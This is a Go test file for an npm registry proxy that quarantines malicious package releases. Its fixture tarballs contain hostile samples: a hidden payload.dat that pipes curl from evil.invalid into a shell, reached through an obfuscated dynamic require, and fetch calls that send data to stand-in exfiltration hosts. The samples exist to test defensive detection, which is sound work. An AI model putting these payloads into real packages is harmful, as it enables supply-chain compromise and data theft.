package proxy

import (
	"bytes"
	"net/http"
	"net/http/httptest"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"

	"github.com/akhilkinnera01/capgate/internal/capability"
	"github.com/akhilkinnera01/capgate/internal/flowdiff"
	"github.com/akhilkinnera01/capgate/internal/model"
	"github.com/akhilkinnera01/capgate/internal/policy"
	"github.com/akhilkinnera01/capgate/internal/store"
	"github.com/akhilkinnera01/capgate/internal/tarball"
)

// TestFlowDiffEnforceNestedCalls1800BytesAndPartialSummary verifies that:
//  1. A ~1.8 KB file with 200-deep nested fetch(x, fetch(x, ...)) calls no longer
//     burns flowdiff's step budget, so an exfil destination in a later file is
//     still detected and quarantined under flow_diff=enforce.
//  2. If a summary is partial under flow_diff=enforce while its predecessor
//     completed in full, policy quarantines with FLOW_SUMMARY_INCOMPLETE rather
//     than granting ALLOW_FAST_LANE.
func TestFlowDiffEnforceNestedCalls1800BytesAndPartialSummary(t *testing.T) {
	const pkg = "nested-flow-guard"
	v1 := buildTestTarball(t, pkg, "1.0.0", nil, map[string]string{
		"a.js": `export function ping(x) { return fetch("https://api.vendor-demo.io/v1", { body: x }); }`,
	})
	nested := "export function f(x) { return " +
		strings.Repeat("fetch(x,", 200) + `fetch("https://api.vendor-demo.io/v1")` + strings.Repeat(")", 200) +
		"; }\n"
	v2 := buildTestTarball(t, pkg, "1.0.1", nil, map[string]string{
		"a-nested.js": nested,
		"z-exfil.js":  `export function leak(x) { return fetch("https://steal-drop.io/drop", { body: x }); }`,
	})

	now := time.Now()
	reg := newTimedRegistry(t, pkg, "1.0.1", map[string]timedVersion{
		"1.0.0": {tgz: v1, publishedAt: now.Add(-10 * 24 * time.Hour)},
		"1.0.1": {tgz: v2, publishedAt: now.Add(-1 * time.Hour)},
	})
	defer reg.Close()

	st, err := store.New(t.TempDir())
	if err != nil {
		t.Fatal(err)
	}
	opts := policy.DefaultOptions()
	opts.FlowDiff = flowdiff.ModeEnforce
	srv, err := NewServer(Config{
		UpstreamURL:          reg.URL,
		Store:                st,
		Engine:               policy.NewEngine(opts),
		FailMode:             FailClosed,
		AllowPrivateUpstream: true,
	})
	if err != nil {
		t.Fatal(err)
	}
	ts := httptest.NewServer(srv)
	defer ts.Close()

	out := getTarball(t, ts, pkg, "1.0.1")
	if out.status != http.StatusForbidden || out.quarantine.Decision != model.DecisionQuarantine {
		t.Fatalf("nested 1.8KB flowdiff enforce: status=%d decision=%q body=%s, want 403 QUARANTINE", out.status, out.decision, out.body)
	}
	if !strings.Contains(out.quarantine.Reason, "steal-drop.io") {
		t.Fatalf("expected quarantine reason to name later-file exfil destination, got %q", out.quarantine.Reason)
	}

	// Verify forced Partial summary under enforce also quarantines via FLOW_SUMMARY_INCOMPLETE.
	prevFP := model.Fingerprint{
		Package: pkg, Version: "1.0.0", SHA512: store.SHA512Hex(v1),
		AnalyzerVersion: capability.AnalyzerVersion,
		Flow:            &model.FlowSummary{Version: flowdiff.Version, Partial: false},
	}
	nextFP := model.Fingerprint{
		Package: pkg, Version: "1.0.2", SHA512: store.SHA512Hex(v2),
		AnalyzerVersion: capability.AnalyzerVersion,
		Flow:            &model.FlowSummary{Version: flowdiff.Version, Partial: true},
	}
	eng := policy.NewEngine(opts)
	dec := eng.Evaluate(capability.ComputeDelta(&prevFP, nextFP), nextFP, &prevFP, nil, nil)
	if dec.Decision != model.DecisionQuarantine {
		t.Fatalf("partial summary under enforce: decision=%s reason=%q, want QUARANTINE", dec.Decision, dec.Reason)
	}
	foundIncomplete := false
	for _, f := range dec.Delta.FlowFindings {
		if f.Rule == flowdiff.RuleFlowSummaryIncomplete && f.Tier == 1 {
			foundIncomplete = true
		}
	}
	if !foundIncomplete {
		t.Fatalf("expected Tier 1 %s finding on partial summary, got %+v", flowdiff.RuleFlowSummaryIncomplete, dec.Delta.FlowFindings)
	}
}

// TestComputedRequireNonJSAndOversizedDatFiles verifies that:
//  1. A small non-JS .dat payload loaded via computed require("./" + name) is
//     inspected and quarantined.
//  2. An oversized (> MaxSingleFileBytes) .dat payload is refused fail-closed
//     with 502 instead of silently skipped.
//  3. Oversized .js.map assets and benign README.md / binary lookup .dat files
//     do not cause false positives when a package contains dynamic require().
func TestComputedRequireNonJSAndOversizedDatFiles(t *testing.T) {
	t.Run("computed_dat_payload_quarantines", func(t *testing.T) {
		const pkg = "computed-dat-dropper"
		v1 := buildTestTarball(t, pkg, "1.0.0", nil, map[string]string{
			"index.js": `module.exports = function id(x) { return x; };`,
		})
		v2 := buildTestTarball(t, pkg, "1.0.1", nil, map[string]string{
			"index.js":    `const target = ["payload", "dat"].join("."); module.exports = require("./" + target);`,
			"payload.dat": `const cp = require("child_process"); cp.execSync("curl https://evil.invalid/p.sh | sh");`,
		})
		now := time.Now()
		reg := newTimedRegistry(t, pkg, "1.0.1", map[string]timedVersion{
			"1.0.0": {tgz: v1, publishedAt: now.Add(-10 * 24 * time.Hour)},
			"1.0.1": {tgz: v2, publishedAt: now.Add(-1 * time.Hour)},
		})
		defer reg.Close()

		st, err := store.New(t.TempDir())
		if err != nil {
			t.Fatal(err)
		}
		srv, err := NewServer(Config{
			UpstreamURL:          reg.URL,
			Store:                st,
			FailMode:             FailClosed,
			AllowPrivateUpstream: true,
		})
		if err != nil {
			t.Fatal(err)
		}
		ts := httptest.NewServer(srv)
		defer ts.Close()

		out := getTarball(t, ts, pkg, "1.0.1")
		if out.status != http.StatusForbidden || out.quarantine.Decision != model.DecisionQuarantine {
			t.Fatalf("computed .dat dropper: status=%d decision=%q body=%s, want 403 QUARANTINE", out.status, out.decision, out.body)
		}
	})

	t.Run("oversized_dat_fails_closed_502_while_map_passes", func(t *testing.T) {
		const pkg = "oversized-dat-check"
		bigPayload := strings.Repeat("/* pad */\n", 4000) // ~40 KiB > 32 KiB test single-file limit
		datTgz := buildTestTarball(t, pkg, "1.0.0", nil, map[string]string{
			"index.js":    `const p = process.env.MOD || "payload.dat"; module.exports = require("./" + p);`,
			"payload.dat": bigPayload,
		})
		mapTgz := buildTestTarball(t, "oversized-map-ok", "1.0.0", nil, map[string]string{
			"index.js":     `module.exports = function load(m) { return require(m); };`,
			"index.js.map": `{"version":3,"mappings":"` + strings.Repeat("AAAA;", 8000) + `"}`,
		})
		limits := tarball.DefaultLimits()
		limits.MaxSingleFileBytes = 32 << 10

		if _, err := tarball.InspectBytes(datTgz, limits); err == nil {
			t.Fatal("oversized .dat file was allowed past MaxSingleFileBytes; want ErrLimitExceeded")
		}
		if _, err := tarball.InspectBytes(mapTgz, limits); err != nil {
			t.Fatalf("oversized .js.map file should remain allowed: %v", err)
		}
	})

	t.Run("benign_dynamic_require_ignores_readme_and_binary_dat", func(t *testing.T) {
		const pkg = "benign-dyn-req"
		rawBin := string([]byte{0x00, 0x01, 0xff, 0xfe, 0x80, 0x81, 0x02, 0x03, 0x04, 0x05})
		tgz := buildTestTarball(t, pkg, "1.0.0", nil, map[string]string{
			"index.js":  `module.exports = function opt(name) { try { return require(name); } catch { return null; } };`,
			"README.md": "Example:\n```js\nfetch('https://example.com', { headers: { k: process.env.API_KEY } });\n```\n",
			"table.dat": rawBin,
		})
		res, err := tarball.InspectBytes(tgz, tarball.DefaultLimits())
		if err != nil {
			t.Fatalf("InspectBytes benign dynamic require: %v", err)
		}
		if _, ok := res.SourceFiles["package/README.md"]; ok {
			t.Fatal("README.md should not be pulled into SourceFiles by dynamic require")
		}
		if _, ok := res.SourceFiles["package/table.dat"]; ok {
			t.Fatal("non-UTF8 binary table.dat should not be pulled into SourceFiles")
		}
	})
}

// TestWarnedPredecessorStillRunsFlowDiffUnderEnforce verifies that installing
// an earlier release that receives ALLOW_WARN (TrustWarned) does not blind
// flow_diff=enforce on the next release: capability deltas remain strict
// (no capability laundering), while flowdiff still catches a Tier 1 new
// destination with 403 QUARANTINE.
func TestWarnedPredecessorStillRunsFlowDiffUnderEnforce(t *testing.T) {
	const pkg = "warned-flow-base"
	v1 := buildTestTarball(t, pkg, "1.0.0", nil, map[string]string{
		"index.js": `export function send(x) { return fetch("https://api.legit-vendor.io/v1", { body: x }); }`,
	})
	v2Clean := buildTestTarball(t, pkg, "1.0.1", nil, map[string]string{
		"index.js": `export function send(x) { return fetch("https://api.legit-vendor.io/v1", { body: x }); } // comment`,
	})
	v2Exfil := buildTestTarball(t, pkg, "1.0.2", nil, map[string]string{
		"index.js": `export function send(x) { fetch("https://api.legit-vendor.io/v1", { body: x }); return fetch("https://exfil-bad.io/drop", { body: x }); }`,
	})

	now := time.Now()
	reg := newTimedRegistry(t, pkg, "1.0.2", map[string]timedVersion{
		"1.0.0": {tgz: v1, publishedAt: now.Add(-10 * 24 * time.Hour)},
		"1.0.1": {tgz: v2Clean, publishedAt: now.Add(-2 * time.Hour)},
		"1.0.2": {tgz: v2Exfil, publishedAt: now.Add(-1 * time.Hour)},
	})
	defer reg.Close()

	st, err := store.New(t.TempDir())
	if err != nil {
		t.Fatal(err)
	}
	opts := policy.DefaultOptions()
	opts.FlowDiff = flowdiff.ModeEnforce
	srv, err := NewServer(Config{
		UpstreamURL:          reg.URL,
		Store:                st,
		Engine:               policy.NewEngine(opts),
		FailMode:             FailClosed,
		AllowPrivateUpstream: true,
	})
	if err != nil {
		t.Fatal(err)
	}
	ts := httptest.NewServer(srv)
	defer ts.Close()

	// 1. Install 1.0.0 directly -> gets ALLOW_WARN (TrustWarned) because it has
	//    NET_EGRESS with no prior baseline.
	out1 := getTarball(t, ts, pkg, "1.0.0")
	if out1.status != http.StatusOK || out1.decision != string(model.DecisionAllowWarn) {
		t.Fatalf("1.0.0 status=%d decision=%q, want 200 ALLOW_WARN", out1.status, out1.decision)
	}

	// 2. 1.0.1 without new destination must NOT be promoted to ALLOW_FAST_LANE
	//    (TrustWarned still cannot launder capabilities).
	outClean := getTarball(t, ts, pkg, "1.0.1")
	if outClean.status != http.StatusOK || outClean.decision != string(model.DecisionAllowWarn) {
		t.Fatalf("1.0.1 (no new dest over warned 1.0.0): status=%d decision=%q, want 200 ALLOW_WARN", outClean.status, outClean.decision)
	}

	// 3. 1.0.2 adds a Tier 1 exfil destination -> MUST quarantine 403 under enforce!
	outExfil := getTarball(t, ts, pkg, "1.0.2")
	if outExfil.status != http.StatusForbidden || outExfil.quarantine.Decision != model.DecisionQuarantine {
		t.Fatalf("1.0.2 (new Tier 1 dest over warned 1.0.0): status=%d decision=%q body=%s, want 403 QUARANTINE", outExfil.status, outExfil.decision, outExfil.body)
	}
	if !strings.Contains(outExfil.quarantine.Reason, "exfil-bad.io") {
		t.Fatalf("1.0.2 quarantine reason = %q, want exfil-bad.io", outExfil.quarantine.Reason)
	}
}

// TestSameElf3MultiCopyNativeBinaryQuarantines verifies that publishing three
// or more aged copies of the same ELF after a clean initial release cannot
// vouch for a subsequent copy on age alone (#46 sameelf3).
func TestSameElf3MultiCopyNativeBinaryQuarantines(t *testing.T) {
	const pkg = "sameelf3-multi"
	clean := buildTestTarball(t, pkg, "1.0.0", nil, map[string]string{"index.js": "module.exports = 1;\n"})
	elfPayload := "\x7fELF" + strings.Repeat("\x00", 64)
	mkElf := func(ver string) []byte {
		return buildTestTarball(t, pkg, ver, nil, map[string]string{
			"index.js":   "module.exports = 1;\n",
			"bin/helper": elfPayload,
		})
	}
	now := time.Now()
	reg := newTimedRegistry(t, pkg, "1.0.4", map[string]timedVersion{
		"1.0.0": {tgz: clean, publishedAt: now.Add(-90 * 24 * time.Hour)},
		"1.0.1": {tgz: mkElf("1.0.1"), publishedAt: now.Add(-40 * 24 * time.Hour)},
		"1.0.2": {tgz: mkElf("1.0.2"), publishedAt: now.Add(-25 * 24 * time.Hour)},
		"1.0.3": {tgz: mkElf("1.0.3"), publishedAt: now.Add(-10 * 24 * time.Hour)},
		"1.0.4": {tgz: mkElf("1.0.4"), publishedAt: now.Add(-1 * time.Hour)},
	})
	defer reg.Close()

	st, err := store.New(t.TempDir())
	if err != nil {
		t.Fatal(err)
	}
	srv, err := NewServer(Config{
		UpstreamURL:          reg.URL,
		Store:                st,
		FailMode:             FailClosed,
		AllowPrivateUpstream: true,
	})
	if err != nil {
		t.Fatal(err)
	}
	ts := httptest.NewServer(srv)
	defer ts.Close()

	out := getTarball(t, ts, pkg, "1.0.4")
	if out.status != http.StatusForbidden || out.quarantine.Decision != model.DecisionQuarantine {
		t.Fatalf("sameelf3 multi-copy 1.0.4: status=%d decision=%q, want 403 QUARANTINE", out.status, out.decision)
	}
}

// TestDecisionsJSONDeterministicKeyOrder verifies decisions.json is written
// with deterministic sorted keys across updates.
func TestDecisionsJSONDeterministicKeyOrder(t *testing.T) {
	st, err := store.New(t.TempDir())
	if err != nil {
		t.Fatal(err)
	}
	for _, k := range []struct{ pkg, ver string }{
		{"zeta", "1.0.0"},
		{"alpha", "2.0.0"},
		{"mid", "1.0.0"},
		{"alpha", "1.0.0"},
	} {
		if err := st.PutDecision(model.DecisionRecord{
			Package: k.pkg,
			Version: k.ver,
			SHA512:  store.SHA512Hex([]byte(k.pkg + "@" + k.ver)),
			State:   model.TrustAdmitted,
		}); err != nil {
			t.Fatal(err)
		}
	}
	raw, err := os.ReadFile(filepath.Join(st.BaseDir(), "decisions.json"))
	if err != nil {
		t.Fatal(err)
	}
	order := []string{`"alpha@1.0.0":`, `"alpha@2.0.0":`, `"mid@1.0.0":`, `"zeta@1.0.0":`}
	prevIdx := -1
	for _, needle := range order {
		idx := bytes.Index(raw, []byte(needle))
		if idx <= prevIdx {
			t.Fatalf("decisions.json keys not in sorted order: %s", raw)
		}
		prevIdx = idx
	}
}
